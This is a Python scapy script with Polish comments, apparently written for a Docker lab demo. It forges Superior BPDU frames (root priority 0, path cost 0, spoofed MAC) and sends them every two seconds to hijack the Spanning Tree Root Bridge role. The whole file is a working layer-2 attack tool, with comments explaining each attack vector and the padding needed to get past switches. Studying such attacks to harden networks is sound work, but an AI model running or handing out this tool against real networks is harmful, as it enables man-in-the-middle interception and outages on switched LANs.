import sys
import time

from scapy.layers.l2 import LLC, STP, Ether
from scapy.packet import Padding
from scapy.sendrecv import sendp

"""
STP Root Hijacking / BPDU Spoofing Tool
---------------------------------------
Ten skrypt wysyła sfałszowane ramki BPDU (Superior BPDU), aby wymusić
reelekcję w sieci i przejąć rolę Root Bridge'a.
"""

ATTACK_MAC = "00:11:22:33:44:55"
ROOT_PRIORITY = 0  # 0 to najwyższy (najlepszy) priorytet w STP


def send_bpdu(iface):
    print(f"[*] Starting STP Root Hijacking on interface: {iface}")
    print(f"[*] Attacker MAC: {ATTACK_MAC}")
    print(f"[*] Broadcasted Priority: {ROOT_PRIORITY} (Superior BPDU)")
    print("[*] Press Ctrl+C to stop the attack.")

    # scapy używa Ethernet 2 domyślnie. Dodanie LLC powiadomi switch, że w ramce jest STP
    pkt_llc = LLC(dsap=0x42, ssap=0x42, ctrl=0x03)

    # 2. Warstwa STP (Spanning Tree Protocol)
    # Komentarz: Tworzymy tzw. "Superior BPDU".
    # Ustawiamy 'rootid' na 0 (najlepszy możliwy) oraz 'pathcost' na 0.
    # To informuje inne switche: "Jestem Root Bridgem i jestem tuż obok".
    pkt_stp = STP(
        bpdutype=0x00,  # Typ: Configuration BPDU
        bpduflags=0x00,
        rootid=ROOT_PRIORITY,  # Wektor ataku: Najniższy priorytet wygrywa
        rootmac=ATTACK_MAC,
        pathcost=0,  # Wektor ataku: Koszt 0 sugeruje bycie Rootem
        bridgeid=ROOT_PRIORITY,
        bridgemac=ATTACK_MAC,
        portid=0x8001,
        age=0,
        maxage=20,
        hellotime=2,
        fwddelay=15,
    )

    # Łączymy warstwy, aby obliczyć faktyczną długość danych
    payload = pkt_llc / pkt_stp

    # 3. Warstwa Ethernet
    # Komentarz: Scapy domyślnie buduje ramki w formacie Ethernet II.
    # W tym demo potrzebujemy formatu IEEE 802.3 (wymaganego przez STP).
    pkt_ether = Ether(
        dst="01:80:c2:00:00:00",  # Adres Multicast dla STP
        src=ATTACK_MAC,
        type=len(payload),  # Wstawiamy długość zamiast typu protokołu
    )

    # 4. Padding (Wypełnienie zerami)
    # Komentarz: Zgodnie ze standardem Ethernet, ramka musi mieć minimum 64 bajty (z CRC)
    # lub 60 bajtów (bez CRC). Nasza ramka STP jest krótsza (~38 bajtów).
    # Bez dodania zer (paddingu), karta sieciowa lub switch odrzuci ją jako "runt frame" (uszkodzoną).
    full_packet = pkt_ether / payload / Padding(load=b"\x00" * 20)

    try:
        while True:
            # sendp() wysyła surową ramkę w warstwie 2
            sendp(full_packet, iface=iface, verbose=0)

            # Wizualizacja działania (kropka co wysłany pakiet)
            sys.stdout.write(".")
            sys.stdout.flush()

            # Standardowy czas Hello Time w STP to 2 sekundy
            time.sleep(2)

    except KeyboardInterrupt:
        print("\n[!] Attack stopped by user.")


def get_interface():
    """Pobiera interfejs z argumentów (np. veth1 dla Docker demo) lub ustawia domyślny."""
    if len(sys.argv) > 1:
        return sys.argv[1]
    return "veth1"


if __name__ == "__main__":
    target_interface = get_interface()
    send_bpdu(target_interface)
